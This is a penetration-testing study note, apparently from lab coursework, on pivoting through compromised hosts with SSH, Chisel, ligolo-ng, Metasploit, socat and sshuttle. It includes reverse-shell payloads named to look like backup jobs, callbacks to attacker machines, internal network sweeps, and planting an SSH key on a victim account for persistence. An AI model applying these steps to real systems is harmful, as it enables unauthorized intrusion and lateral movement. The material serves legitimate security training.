# Pivoting, Tunneling & Port Forwarding

#Pivoting #Tunnel #Tunneling #PortForwarding #SOCKS #Chisel #Ligolo #proxychains #sshuttle #dnscat2 #reGeorg #DNSTunneling #ICMPTunneling #LateralMovement #macOS

## What is this?

Use a compromised host (pivot/beachhead) to relay traffic into internal network segments not reachable from the attack machine. Covers dynamic SOCKS proxies, local/remote port forwarding, SSH tunneling, Ligolo-ng, Chisel, and proxychains. Essential for lateral movement after initial access. Pairs with [[Password Attacks]], [[Metasploit]], [[Exploit & File Transfers]].

---

## Tools

| Tool | Purpose |
|---|---|
| [[Tools/Remote Access/ligolo-ng\|Ligolo-ng]] | TUN agent tunnel — transparent routing, no proxychains needed (preferred). Kali: `sudo apt install ligolo-ng ligolo-ng-common-binaries` |
| [[Tools/Remote Access/Chisel\|Chisel]] | TCP/UDP tunnel over HTTP — SOCKS5 (incl. UDP via `udpsocks`). Kali: `chisel` + `chisel-common-binaries` |
| `ssh` | Native port forwarding (`-L`, `-R`, `-D`) + dynamic SOCKS proxy (standard binary) |
| [[Tools/Remote Access/Proxychains\|proxychains]] | Route any tool through a SOCKS/HTTP proxy |
| [[Tools/Payloads & Shells/metasploit\|Metasploit]] | `route`/autoroute, `socks_proxy`, `portfwd` modules |
| [[Tools/Remote Access/sshuttle\|sshuttle]] | VPN-over-SSH — routes entire subnet transparently |
| [[Tools/Remote Access/socat\|socat]] | Port relay and forwarding (incl. UDP) |
| [[Tools/Remote Access/dnscat2\|dnscat2]] | DNS-tunneled C2 + covert pivoting |
| [[Tools/Remote Access/reGeorg\|reGeorg]] / [Neo-reGeorg](https://github.com/L-codes/Neo-reGeorg) | SOCKS proxy over HTTP via an uploaded webshell — when no direct egress (Neo = maintained, keyed, py3) |
| [[Tools/Network/netsh\|netsh]] | Windows built-in `portproxy` port forwarding |
| [rpivot](https://github.com/klsecservices/rpivot) | Reverse SOCKS proxy that can authenticate through a corporate **NTLM proxy** (legacy, Python 2) |
| [ptunnel-ng](https://github.com/utoni/ptunnel-ng) | TCP-over-ICMP tunnel — when only ping egress is allowed |

---

## Core Concepts

| Term | Meaning |
|------|---------|
| **Pivot Host** / Beachhead / Jump Host | Compromised host used to reach other network segments |
| **Pivoting** | Using a compromised host to move laterally into other networks |
| **Tunneling** | Encapsulating traffic inside another protocol to bypass firewalls |
| **Lateral Movement** | Expanding access to additional hosts, apps, and services within a segment |
| **Port Forwarding** | Redirecting traffic from one port/host to another |
| **SOCKS4** | TCP proxy — no auth, no UDP |
| **SOCKS5** | TCP proxy — supports auth and UDP |
| **Transparent Proxy** | Intercepts traffic from non-proxy-aware tools and routes it through a tunnel |

```mermaid
flowchart LR
    Atk["Attacker<br/>10.10.14.x"] -->|"initial access"| Pivot
    subgraph Pivot["Pivot / Beachhead — dual-homed"]
        direction TB
        Ext["ext NIC<br/>10.129.x.x"]
        Int["int NIC<br/>172.16.5.129"]
    end
    Pivot -->|"relays traffic"| Net
    subgraph Net["Internal subnet 172.16.5.0/24 — no direct route from attacker"]
        direction TB
        H1["172.16.5.19<br/>SMB / RDP"]
        H2["172.16.5.25"]
        DC["172.16.5.5<br/>Domain Controller"]
    end
```

---

## Network Enumeration (from pivot host)

```bash
# Linux
ip a                    # Interfaces and IPs
ip route                # Routing table — shows which subnets are reachable
cat /etc/hosts
arp -a                  # Adjacent hosts from ARP cache

# Windows
ipconfig /all
route print
arp -a
```

### Ping sweeps (discover hosts in internal subnet)

```bash
# Linux bash
for i in {1..254}; do (ping -c 1 172.16.5.$i | grep "bytes from" &); done

# Windows CMD (inside a .bat file double the percent signs: %%i)
for /L %i in (1,1,254) do ping 172.16.5.%i -n 1 -w 100 | find "Reply"

# Windows PowerShell (5.1 and 7)
1..254 | % {"172.16.5.$($_): $(Test-Connection -Count 1 -ComputerName 172.16.5.$($_) -Quiet)"}

# Metasploit
run post/multi/gather/ping_sweep RHOSTS=172.16.5.0/23
```

### TCP sweeps (when ICMP is dropped)

Windows Defender Firewall drops inbound echo by default, so a ping sweep under-counts Windows hosts. Knock on a port every Windows box answers (445, 135, 3389) or every Linux box answers (22) instead — from the pivot, with nothing uploaded:

```bash
# Linux pivot — bash /dev/tcp, 1 s timeout per probe, parallel
for i in {1..254}; do for p in 22 445 3389; do (timeout 1 bash -c "echo >/dev/tcp/172.16.5.$i/$p" 2>/dev/null && echo "172.16.5.$i:$p open" &); done; done; wait
```
```powershell
# Windows pivot — TcpClient with a 300 ms timeout (Test-NetConnection is far too slow for a sweep)
foreach ($i in 1..254) { foreach ($p in 445,3389) { $c = New-Object Net.Sockets.TcpClient
  if ($c.ConnectAsync("172.16.5.$i",$p).Wait(300) -and $c.Connected) { "172.16.5.$i`:$p open" }; $c.Dispose() } }
# PowerShell 7 only: Test-Connection 172.16.5.10 -TcpPort 445 -TimeoutSeconds 1
```
Both lab-verified against a local listener; a bounded full-range version (batching, timeouts, SOCKS use) is [[Exploits/Port scanner|Port scanner]]. Once a tunnel is up you can scan from Kali instead — with ligolo-ng `nmap -sn`/ICMP works directly; through SOCKS it's `-sT -Pn` only.

---

## SSH Port Forwarding

Which side hosts the listener is the whole game — `-L` and `-D` listen on the attacker, `-R` listens on the pivot:

```mermaid
flowchart LR
    subgraph L["-L  local forward"]
        direction LR
        La["Attacker<br/>listen :1234"] -->|"SSH"| Lp["Pivot"] -->|"connects"| Lt["Target :3306"]
    end
    subgraph R["-R  remote / reverse forward"]
        direction LR
        Rp["Pivot<br/>listen :9090"] -->|"SSH back"| Ra["Attacker"] -->|"connects"| Rs["Attacker svc :9050"]
    end
    subgraph D["-D  dynamic SOCKS"]
        direction LR
        Da["Attacker<br/>SOCKS :9050"] -->|"SSH"| Dp["Pivot"] -->|"any host : any port"| Dn["Internal network"]
    end
```

### Local port forwarding (-L)

Forward a port on your local machine through SSH to a service on the remote side.

```bash
# Forward localhost:1234 → target:3306 (MySQL)
ssh -L 1234:localhost:3306 user@10.129.202.64

# Multiple ports
ssh -L 1234:localhost:3306 -L 8080:localhost:80 user@10.129.202.64

# Verify
nmap -v -sV -p1234 localhost
netstat -antp | grep 1234
```

> [!warning] **Forwarding a loopback-only web UI? Firefox will bypass your proxy for `localhost`.** When you pull an internal service to `127.0.0.1:<port>` with `-L` and try to view it through Burp, Firefox sends localhost traffic **direct**, so Burp sees nothing and the requests never get logged/intercepted. Fix: `about:config` → set **`network.proxy.allow_hijacking_localhost = true`** (or forward to a `/etc/hosts` alias instead of `127.0.0.1`). Same trap bites any "proxy the tunneled loopback app" workflow.

### Dynamic port forwarding (-D) — SOCKS proxy

Creates a SOCKS proxy on your local machine — route all proxychains traffic through it. One listener reaches *any* host/port the pivot can reach, instead of one tunnel per service.

```bash
ssh -D 9050 user@10.129.202.64
```

Then configure proxychains and use normally:

```bash
proxychains nmap -sT -Pn -p22,80,443 172.16.5.19
proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123
```

### Remote / reverse port forwarding (-R)

Pivot host connects out to attacker and creates a reverse tunnel. Useful when you can't reach the pivot directly.

```bash
# Run on ATTACKER — tells pivot host to forward its port 9090 → attacker's port 9050
ssh -R <pivotIP>:9090:0.0.0.0:9050 ubuntu@<pivotIP> -vN

# Safe default — bind the pivot's LOOPBACK (always allowed), then use it from on-box
ssh -R 9090:0.0.0.0:9050 ubuntu@<pivotIP> -vN
```
The `0.0.0.0` in the *destination* half means "connect to this box" — Linux treats a connect to 0.0.0.0 as localhost. `127.0.0.1:9050` is the clearer spelling and doesn't depend on that OS quirk.

> [!tip] **Tunnel-only SSH sessions:** `-N` (no remote command) + `-f` (background after auth) + `-o ExitOnForwardFailure=yes` (exit instead of silently running without the forward if the port is taken — the default is `no`). E.g. `ssh -fN -o ExitOnForwardFailure=yes -D 9050 user@pivot`.

> [!tip] **Add a forward to an SSH session you already have.** Type `Enter` `~C` then `-D 9050` (or `-L …`/`-R …`) at the ssh prompt. Since **OpenSSH 9.2 the `~C` command line is off by default** (`EnableEscapeCommandline no` — confirmed in Kali's OpenSSH 10.6 `ssh -G`), so start the session with `-o EnableEscapeCommandline=yes` if you expect to need it.

> [!warning] **A bind address on `-R` is ignored unless the pivot's sshd allows it.** `man 5 sshd_config`: *"By default, sshd binds remote port forwardings to the loopback address"* and **`GatewayPorts` defaults to `no`**. So `-R <pivotIP>:9090:...` quietly gives you `127.0.0.1:9090` **on the pivot** — other internal hosts can't reach it, and you get no error. To expose it network-wide the pivot needs `GatewayPorts yes` (bind wildcard) or `clientspecified` (honour your address) in `/etc/ssh/sshd_config` + an sshd reload — a config change on a target, so prefer the loopback form, or relay it onward with socat/netsh instead.

### SSH ProxyJump (-J)

Chain SSH through one or more jump hosts without setting up a tunnel manually.

```bash
# SSH directly to internal host via pivot
ssh -J user@10.129.202.64 user@172.16.5.19

# Multiple hops
ssh -J user@pivot1,user@pivot2 user@internal-host

# Use with SCP through a jump host
scp -J user@pivot /tmp/file user@172.16.5.19:/tmp/file
```

### SSH ProxyCommand (older alternative to -J)

```bash
ssh -o ProxyCommand="ssh -W %h:%p user@pivot" user@172.16.5.19
```

---

## ProxyChains

Forces non-proxy-aware tools to route through a SOCKS proxy.

### Config

```bash
sudo nano /etc/proxychains.conf
# Or:
sudo nano /etc/proxychains4.conf
```

Key settings:

```bash
# At the bottom — set your proxy
socks4  127.0.0.1 9050    # Kali's default line — SSH -D speaks SOCKS4 and 5; Metasploit socks4a
socks5  127.0.0.1 1080    # chisel R:socks, Neo-reGeorg, other SOCKS5 proxies
# (ligolo-ng is NOT a SOCKS proxy — it's a TUN route; no proxychains entry needed)

# proxy_dns (on by default) resolves names through the proxy — comment it out only if
# hostname lookups break and you're targeting by IP anyway
proxy_dns
```

```bash
# Verify tunnel is working — --socks5-hostname resolves names at the far end (plain --socks5 resolves locally)
curl --socks5-hostname 127.0.0.1:1080 http://172.16.5.19

# Then use normally (-q silences the per-connection [proxychains] chatter)
proxychains -q nmap -sT -Pn -n -p22,80,443,3389 172.16.5.19
proxychains -q nxc smb 172.16.5.0/24        # NetExec — Kali's replacement for crackmapexec
proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123
proxychains firefox-esr http://172.16.5.135:80
```

> ProxyChains can be slow. Use `-sT` (TCP connect) with nmap — SYN scan, UDP scan, ping and OS detection don't work through SOCKS. Add `-n` (no reverse DNS) and trim the port list; a full `-p-` through SOCKS takes hours. Keep several proxy setups side-by-side with `proxychains -f ~/pc-pivot2.conf …`.

---

## Chisel

Fast TCP/UDP tunneling over HTTP, encrypted with SSH. One binary, works on Linux and Windows.

### Get binary

```bash
# Release assets are VERSION-STAMPED (chisel_1.12.0_linux_amd64.gz), so a static
# /releases/latest/download/chisel_linux_amd64.gz URL 404s. Resolve it from the API:
curl -s https://api.github.com/repos/jpillora/chisel/releases/latest \
  | grep -o 'https://[^"]*linux_amd64\.gz' | head -1 | xargs -r curl -sLO
gunzip chisel_*_linux_amd64.gz && mv chisel_*_linux_amd64 chisel && chmod +x chisel

# Kali also packages it — check before downloading anything
which chisel || sudo apt install chisel

# Windows / macOS pivots: swap the grep for windows_amd64.gz or darwin_arm64.gz
# Transfer to pivot host
scp chisel user@10.129.202.64:~/
```

### Forward SOCKS (pivot hosts the server)

```bash
# Pivot host — run chisel server
./chisel server -v -p 9001 --socks5

# Attacker — connect and create SOCKS proxy on local port 1080
./chisel client -v 10.129.202.64:9001 socks
# Edit /etc/proxychains.conf: socks5 127.0.0.1 1080
```

### Reverse SOCKS (attacker hosts the server — preferred when pivot can't receive inbound)

```bash
# Attacker — run reverse server (--reverse is all R: remotes need; no sudo for a high port)
chisel server --reverse -v -p 9001 --auth tester:'S0meLongPass'

# Pivot host — connect back to attacker
./chisel client -v --auth tester:'S0meLongPass' 10.10.14.17:9001 R:socks
# Proxy on attacker at 127.0.0.1:1080
```

> [!warning] **Lock the reverse server down.** Without `--auth`, anyone who can reach your chisel port can open `R:` listeners *on your box* or use your tunnel. `--auth user:pass` on both ends fixes that (a wrong password = `Authentication failed`, and the client keeps retrying — lab-verified). Pin the server key too: the server logs `Fingerprint …` at start-up; give the client `--fingerprint <that value>`.

> [!warning] **`R:socks` binds `127.0.0.1:1080`, but other `R:` port forwards bind ALL interfaces** on your box (lab-verified with `ss`: `R:socks` → `127.0.0.1:1080`, `R:18154:…` → `*:18154`). On a shared VPN that publishes the internal service to everyone on it. Prefix the local interface: `R:127.0.0.1:8080:172.16.5.19:80`.

> [!note] **`--socks5` is for *forward* SOCKS only** — it enables the *server's* own SOCKS endpoint, which a client reaches with a plain `socks` remote. For `R:socks` the exit node is the **client**, so `--reverse` alone is enough (tested both ways on chisel 1.12.1: identical result). Harmless to pass, but it misleads you about which side proxies.

### Port forwarding with chisel

```bash
# Forward attacker port 8080 → internal target 172.16.5.19:80
./chisel client 10.129.202.64:9001 8080:172.16.5.19:80

# Reverse forward — internal target port accessible on attacker (loopback only)
./chisel client 10.10.14.17:9001 R:127.0.0.1:8080:172.16.5.19:80

# Expose the PIVOT'S OWN loopback service — the stable-SSH trick below in one remote
./chisel client 10.10.14.17:9001 R:127.0.0.1:2222:127.0.0.1:22
```

**Getting the binary onto the pivot:** Kali's `chisel-common-binaries` package ships every build — `/usr/share/chisel-common-binaries/chisel_<ver>_{linux_amd64,darwin_arm64,windows_amd64.exe,…}` and `/usr/share/windows-resources/binaries/chisel_amd64.exe`. Serve that directory instead of fetching from GitHub. Keep the pivot's chisel on the **same version** as yours.

### Chisel carries UDP too

The remote spec takes a trailing `/<protocol>` (defaults to `tcp`), so chisel tunnels UDP without a separate socat relay — useful for internal DNS, SNMP, and Kerberos/NTP:

```bash
# Attacker's 15353/udp → internal DNS server 172.16.5.10:53
./chisel client 10.129.202.64:9001 15353:172.16.5.10:53/udp
dig -p 15353 @127.0.0.1 inlanefreight.local

# Reverse direction works the same
./chisel client 10.10.14.17:9001 R:127.0.0.1:1161:172.16.5.20:161/udp
```

**UDP through SOCKS (`udpsocks`) — chisel 1.13.0+, which Kali now ships.** `udpsocks` is a SOCKS5 proxy that also does **UDP ASSOCIATE**, so one listener carries TCP *and* UDP to any internal host:

```bash
./chisel client --auth tester:'S0meLongPass' 10.10.14.17:9001 R:11080:udpsocks    # pivot → attacker 127.0.0.1:11080 (TCP+UDP)
```
Lab-verified on 1.13.0: a raw SOCKS5 UDP ASSOCIATE through `R:11080:udpsocks` reached a UDP echo service and returned the reply. Both chisel ends must be ≥1.13. **proxychains still can't use it** (it hooks TCP `connect()` only) — you need a client that speaks UDP ASSOCIATE natively, so for `dig`/`snmpwalk` the fixed `/udp` remote above is simpler, or relay UDP with [[#UDP Pivoting via Socat|socat]].

---

## Scenario — Turn a foothold into a stable SSH shell (localhost-bound sshd)

The single most common privesc-stabilization chain: you have a shell, the box runs SSH, but your external `nmap` says **port 22 is closed/filtered**. It usually isn't off — `sshd` is **bound to `127.0.0.1`** (or firewalled from the VPN), so it's invisible from outside but fully reachable *from the box itself*. Drop a key, tunnel the loopback port back to yourself, and SSH in for a fully-interactive, persistent session — no more fragile reverse shell. This is the shape of HTB **Era** (worked example below).

```mermaid
flowchart TD
    A["Foothold shell<br/>(reverse shell / webshell, low-priv user A)"] --> B{"Target account?<br/>need one with a real shell<br/>+ the loot"}
    B -->|already user B| D
    B -->|creds reused| C["su user B<br/>(e.g. su eric, password from cracked DB)"]
    C --> D["Drop YOUR public key<br/>into ~userB/.ssh/authorized_keys"]
    D --> E{"Is sshd actually listening?<br/>ss -tlnp | grep ':22'"}
    E -->|"127.0.0.1:22 only"| F["Reverse-tunnel the loopback port<br/>chisel R: / ssh -R / ligolo 240.0.0.1"]
    E -->|"0.0.0.0:22, just VPN-filtered"| F
    F --> G["ssh -i yourkey through the tunnel<br/>= stable interactive shell as user B"]
```

**The chain, step by step (reusable):**

1. **Confirm SSH is really there, just internal.** A closed port on your scan proves nothing — check on-box:
   ```bash
   ss -tlnp | grep ':22'          # LISTEN 127.0.0.1:22  → bound to loopback, external scan can't see it
   ps aux | grep '[s]shd'         # daemon is running
   ```
2. **Land on the right account.** You want the user who owns the flag / has a real login shell. If that's not the user you landed as but you have their password (classic: reused from a cracked app DB), `su` to them first:
   ```bash
   su eric        # password 'america' reused from the web-app DB
   ```
3. **Drop your key** into that user's `authorized_keys` — see [[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc#Stabilize First — Drop an SSH Key (no password needed)|Linux Priv Esc → Drop an SSH Key]] for perms/pitfalls (`~/.ssh` 700, `authorized_keys` 600, or sshd silently refuses):
   ```bash
   # attacker:  ssh-keygen -t ed25519 -f eric_key -N ''   → copy eric_key.pub
   mkdir -p ~/.ssh && chmod 700 ~/.ssh
   echo 'ssh-ed25519 AAAA... attacker' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
   ```
4. **Bring loopback:22 back to your box.** Any reverse tunnel works; pick by what the pivot can reach. Reverse-port-forward is cleanest for one service:
   ```bash
   # Attacker — chisel reverse server (reverse-proxy port convention: 9001+)
   sudo ./chisel server --reverse -v -p 9001

   # Pivot (target) — expose ITS 127.0.0.1:22 on the attacker's 127.0.0.1:2222
   ./chisel client 10.10.14.x:9001 R:2222:127.0.0.1:22
   ```
   Or reverse **SOCKS** + proxychains, if you'd rather one proxy for everything (`127.0.0.1` then means the *pivot's* loopback):
   ```bash
   sudo ./chisel server --reverse -v -p 9001 --socks5      # attacker
   ./chisel client 10.10.14.x:9001 R:socks                  # pivot
   # /etc/proxychains.conf: socks5 127.0.0.1 1080
   ```
   Alternatives: `ssh -R 2222:127.0.0.1:22 attacker@10.10.14.x` from the pivot, or ligolo's [[#Reach the pivot's OWN localhost services (240.0.0.1)|240.0.0.1 loopback mapping]].
5. **SSH in over the tunnel** with your key — a real TTY, survives dropped connections, `sudo`/`su`/`vi` all work, and it doubles as persistence:
   ```bash
   ssh -i eric_key -p 2222 eric@127.0.0.1          # port-forward form
   proxychains ssh -i eric_key eric@127.0.0.1      # reverse-SOCKS form
   ```

> [!tip] **Why not just `ssh -R` from the pivot and skip chisel?** You can — if the pivot has an `ssh` client and can reach your listener. chisel wins when the pivot's outbound is HTTP-only, when there's no `ssh` binary, or when you want the tunnel to survive independently of a shell. All three routes deliver the same thing: the target's `127.0.0.1:22` on your loopback.

> [!warning] **Key works, session dies instantly?** That's not an auth failure — auth already succeeded (you'd see `Last login:` first). A broken login script (`/etc/profile`, `~/.profile`) under `set -e` is killing the shell. Force a non-login shell: `ssh -i eric_key -p 2222 eric@127.0.0.1 -t 'bash --noprofile --norc'`. Full detail in [[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc|Linux Priv Esc]].

---

## ligolo-ng

Modern reverse tunneling tool. Creates a TUN interface on the attacker — routed traffic goes directly through the tunnel without proxychains (it builds a userland network stack with gVisor). Much faster than chisel + proxychains for scanning.

Two binaries: `proxy` (runs on attacker) and `agent` (runs on pivot). On Kali, `sudo apt install ligolo-ng ligolo-ng-common-binaries` gives you `ligolo-proxy` / `ligolo-agent` on the PATH **plus every agent build** in `/usr/share/ligolo-ng-common-binaries/` (`ligolo-ng_agent_<ver>_{linux,darwin,windows}_{amd64,arm64}`) and `/usr/share/windows-resources/binaries/ligolo-ng_agent_amd64.exe` — no GitHub download needed. Below, `./proxy` = `ligolo-proxy`.

> [!important] **v0.6+ does everything from the console — no manual `ip` commands.** Older guides (and the manual method below) use `ip tuntap`/`ip route`. On ligolo-ng ≥ v0.6 create the interface and routes *inside the proxy console* instead — cleaner, no root `ip` juggling, and routes persist to the config file:
> ```text
> ligolo-ng » interface_create --name ligolo
> ligolo-ng » interface_add_route --name ligolo --route 172.16.5.0/24
> ligolo-ng » session                         # select the agent's session
> [Agent : ...] » tunnel_start --tun ligolo    # traffic now flows
> ```
> Then scan directly: `nmap -sV 172.16.5.19` (no proxychains). The manual `ip` method below still works and is fine to know for older builds.

### Setup — one time on attacker (Kali), *manual method / older builds*

```bash
# Create TUN interface (skip this if you used interface_create in the console)
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
```

### Get binaries

```bash
# Assets are version-stamped (ligolo-ng_agent_0.9.2_linux_amd64.tar.gz), so the old
# /releases/latest/download/agent_linux_amd64.tar.gz URL 404s. Resolve from the API:
API=https://api.github.com/repos/nicocha30/ligolo-ng/releases/latest
curl -s $API | grep -o 'https://[^"]*proxy_[0-9.]*_linux_amd64\.tar\.gz' | head -1 | xargs -r curl -sLO
curl -s $API | grep -o 'https://[^"]*agent_[0-9.]*_linux_amd64\.tar\.gz' | head -1 | xargs -r curl -sLO
tar -xzf ligolo-ng_proxy_*_linux_amd64.tar.gz
tar -xzf ligolo-ng_agent_*_linux_amd64.tar.gz

# Other pivot OSes — swap the pattern (agent builds: windows, darwin, freebsd, openbsd;
# each amd64/arm64, so an Apple-Silicon or ARM pivot is covered too)
curl -s $API | grep -o 'https://[^"]*agent_[0-9.]*_windows_amd64\.zip' | head -1 | xargs -r curl -sLO
```

### Start proxy on attacker

```bash
sudo ./proxy -selfcert -laddr 0.0.0.0:11601
# Writes ligolo-ng.yaml (interfaces/routes persist) into the CWD — start it from a per-engagement dir.
```

### Run agent on pivot host

```bash
# Linux pivot
./agent -connect 10.10.14.x:11601 -ignore-cert

# Windows pivot
.\agent.exe -connect 10.10.14.x:11601 -ignore-cert
```

`-ignore-cert` accepts *any* certificate — fine on a lab VPN, but on a client network pin it instead: run `certificate_fingerprint` in the proxy console and start the agent with `-accept-fingerprint <sha256>`. (Both confirmed in 0.9.2's command/flag lists.)

### In the proxy console (after agent connects)

```bash
ligolo-ng » session                     # list sessions
ligolo-ng » session                     # select session (enter number)
[Agent] » start                         # start the tunnel (alias of tunnel_start)
```

> [!tip] **`autoroute` does interface + routes + tunnel in one step.** After selecting the session, `autoroute` reads the agent's own interface list, prompts you to multi-select which of its subnets to route, then creates the interface, adds those routes, and starts the tunnel — the fastest path when you just want "route whatever this pivot can see." The step-by-step commands below are the manual equivalent when you want control over naming/subnets.

### Add route to internal subnet (attacker)

```bash
# Route traffic for internal subnet through the ligolo TUN interface
sudo ip route add 172.16.5.0/24 dev ligolo

# Verify
ip route show
ping 172.16.5.19       # direct ping — no proxychains needed
nmap -sV 172.16.5.19   # direct scan
```

### Reach the pivot's OWN localhost services (240.0.0.1)

A service bound to `127.0.0.1` on the pivot (a DB, an admin panel, a second C2) isn't reachable through a normal subnet route — from the attacker, `127.0.0.1` means *your* machine. ligolo maps the agent's loopback to the reserved address **`240.0.0.1`**. Route it, then hit `240.0.0.1`:

```text
ligolo-ng » interface_add_route --name ligolo --route 240.0.0.1/32
# manual method: sudo ip route add 240.0.0.1/32 dev ligolo
```

```bash
# Now the pivot's own 127.0.0.1:3306 is reachable at 240.0.0.1:3306
mysql -h 240.0.0.1 -u root -p
curl http://240.0.0.1:8080/
```

### Agent bind mode (agent listens instead of connecting back)

When the pivot can't dial out to you (strict egress) but you *can* reach the pivot, flip the direction — the agent listens and the proxy connects to it:

```bash
# On the pivot — agent binds and waits.  -bind TAKES THE ADDRESS itself:
./agent -bind 0.0.0.0:11601

# In the proxy console — connect out to the agent
ligolo-ng » connect_agent --ip <pivot_ip>:11601 --ignore-cert
```

> [!warning] **`-laddr` and `-selfcert` are *proxy* flags, not agent flags.** The agent's bind option is a single string flag — `-bind ip:port` — so `-bind -laddr …` makes Go read `-laddr` as `-bind`'s value and the listener never comes up right. Verified against `cmd/agent/main.go`: the agent's flags are `-connect`, `-bind`, `-ignore-cert`, `-accept-fingerprint`, `-proxy` (route the connect-back through an HTTP/SOCKS proxy the pivot already has), `-ua`, `-retry`/`-retry-delay`, `-reconnect`/`-reconnect-delay`/`-reconnect-timeout`, `-v`, `-version`. The TLS/cert and `-laddr` listen-address flags live on the *proxy* side.

### Double pivot with ligolo-ng (pivot → internal host → deeper subnet)

Add a listener on the pivot host that forwards to a third host:

```text
[Agent] » listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601
```

Run a second agent on the internal host, connecting to the pivot's listener:

```bash
./agent -connect 172.16.5.19:11601 -ignore-cert
```

Back in the proxy console — a new session appears. **Each tunnel needs its own TUN interface** — the first one is already bound to Pivot1's session — so create a second one for it:

```text
ligolo-ng » interface_create --name ligolo2
ligolo-ng » interface_add_route --name ligolo2 --route 172.16.6.0/24
ligolo-ng » session                          # pick the new (deeper) agent
[Agent2] » tunnel_start --tun ligolo2
```

---

## Metasploit Pivoting

### SOCKS proxy via Metasploit

```bash
use auxiliary/server/socks_proxy
set SRVPORT 9050
set SRVHOST 0.0.0.0
set version 4a
run -j

# Edit /etc/proxychains.conf: socks4 127.0.0.1 9050
```

### Autoroute (tell Metasploit to route subnet through a session)

```bash
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 172.16.5.0
run

# Or from msfconsole — the native command (same effect, no module)
route add 172.16.5.0/23 1           # subnet → session 1
route print

# Legacy meterpreter script (prints a deprecation warning, still works)
run autoroute -s 172.16.5.0/23
run autoroute -p            # list active routes
```
Routes only apply to Metasploit's own modules (scanners, exploits); to use external tools, add `auxiliary/server/socks_proxy` on top and point proxychains at it.

### Port forwarding from meterpreter

```bash
# Forward: local 3300 → internal 172.16.5.19:3389
portfwd add -l 3300 -p 3389 -r 172.16.5.19

# Reverse forward: internal host port 1234 → attacker 8081
portfwd add -R -l 8081 -p 1234 -L 10.10.14.18
```

> [!note] **The flags change meaning when `-R` is set** (from meterpreter's `portfwd` source). Easy to reverse by accident:
>
> | Flag | Forward (default) | Reverse (`-R`) |
> |---|---|---|
> | `-l` | local port to **listen** on (your box) | local port to **connect** to |
> | `-p` | remote port to **connect** to | remote port to **listen** on |
> | `-r` | remote host to connect to | — |
> | `-L` | local host to listen on (optional) | local host to connect to |

### Multi/handler for reverse shell through pivot

```bash
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LPORT 8081
set LHOST 0.0.0.0
run
```

### Msfvenom — staged payloads for pivoting

```bash
# Windows reverse — connects back through pivot
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=172.16.5.129 LPORT=1234 -f exe -o backupscript.exe

# Linux reverse
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.18 LPORT=8080 -f elf -o backupjob

# Bind shell on victim (attacker connects to victim)
msfvenom -p windows/x64/meterpreter/bind_tcp LPORT=8443 -f exe -o backupscript.exe
```

---

## Socat (port relay)

Useful on a pivot host to forward traffic without SSH.

```bash
# Pivot listens on 8080, forwards to attacker:80
socat TCP4-LISTEN:8080,fork TCP4:10.10.14.18:80

# Pivot listens on 8080, forwards to internal:8443
socat TCP4-LISTEN:8080,fork TCP4:172.16.5.19:8443
```

### UDP Pivoting via Socat

For services that use UDP (DNS, SNMP, NTP) — TCP tunnels won't carry them; relay with socat on the pivot host.

```bash
# Forward UDP port 53 from pivot → internal DNS server
# Run on pivot host:
socat UDP4-LISTEN:53,fork UDP4:172.16.5.10:53

# Forward UDP 161 (SNMP) → internal host
socat UDP4-LISTEN:161,fork UDP4:172.16.5.20:161

# Then query against pivot's IP from attacker:
snmpwalk -v2c -c public 10.129.202.64 1.3.6.1.2.1.1
dig @10.129.202.64 inlanefreight.local
```

---

## sshuttle

Python transparent proxy — creates iptables rules on attacker to route a subnet through SSH. No proxychains needed.

```bash
sudo apt-get install sshuttle

# Run as YOUR user — sshuttle calls sudo itself for the firewall rules. Prefixing sudo makes it
# SSH as root, so your keys / ssh-agent / known_hosts aren't used.
sshuttle -r ubuntu@10.129.202.64 172.16.5.0/23 -v

# Multiple subnets
sshuttle -r ubuntu@10.129.202.64 172.16.5.0/23 10.10.10.0/24 -v

# Let sshuttle discover the pivot's own subnets, and forward DNS through the tunnel
sshuttle -r ubuntu@10.129.202.64 -N --dns -v

# Key auth: pass ssh options through
sshuttle -r ubuntu@10.129.202.64 172.16.5.0/23 --ssh-cmd 'ssh -i ./id_ed25519'
```

| Flag | Use |
|---|---|
| `-N` / `--auto-nets` | ask the pivot for its routes instead of naming subnets by hand |
| `--dns` | capture local DNS and resolve it on the pivot — needed to reach AD hosts by name |
| `-H` / `--auto-hosts` | scan for internal hostnames and add them to your `/etc/hosts` |
| `-x <subnet>` | exclude a subnet (e.g. keep your SSH route out of the tunnel) |
| `--python <path>` | point at the pivot's python if the default isn't found |

> Direct scans work without proxychains — sshuttle handles routing transparently. It needs **root on the attacker** (it installs firewall rules) and **python on the pivot**; it does **not** carry inbound/bind connections or non-IP protocols.

---

## rpivot

Python SOCKS4 proxy — useful when other tools aren't available.

```bash
git clone https://github.com/klsecservices/rpivot.git

# Attacker — start server (proxy on 9050, pivot connects on 9999)
python2.7 server.py --proxy-port 9050 --server-port 9999 --server-ip 0.0.0.0

# Transfer client to pivot host, then run:
python2.7 client.py --server-ip 10.10.14.18 --server-port 9999

# Use via proxychains
proxychains firefox-esr 172.16.5.135:80
```

**Why you'd still reach for it — corporate NTLM proxies.** If the pivot's only way out is an authenticating web proxy, rpivot's client authenticates to it (password or pass-the-hash):

```bash
python2.7 client.py --server-ip 10.10.14.18 --server-port 9999 \
  --ntlm-proxy-ip 172.16.5.10 --ntlm-proxy-port 8080 --domain INLANEFREIGHT.LOCAL --username svc_web --password 'P@ss'
# or --hashes LMHASH:NTHASH instead of --password
```
Kali no longer ships Python 2 — run the **server** side in a `python:2.7` container or use the pivot's own python2; the client must match whatever the pivot has. (chisel `--proxy` and ligolo's agent `-proxy` can ride a plain or Basic-auth HTTP/SOCKS proxy, but not NTLM.)

---

## Windows Pivoting Tools

### Netsh portproxy (built-in)

```cmd
:: Needs an ADMIN prompt, and the IP Helper service (iphlpsvc) running — portproxy is implemented by it
sc query iphlpsvc

:: Pivot listens on 8080, forwards to internal host:3389
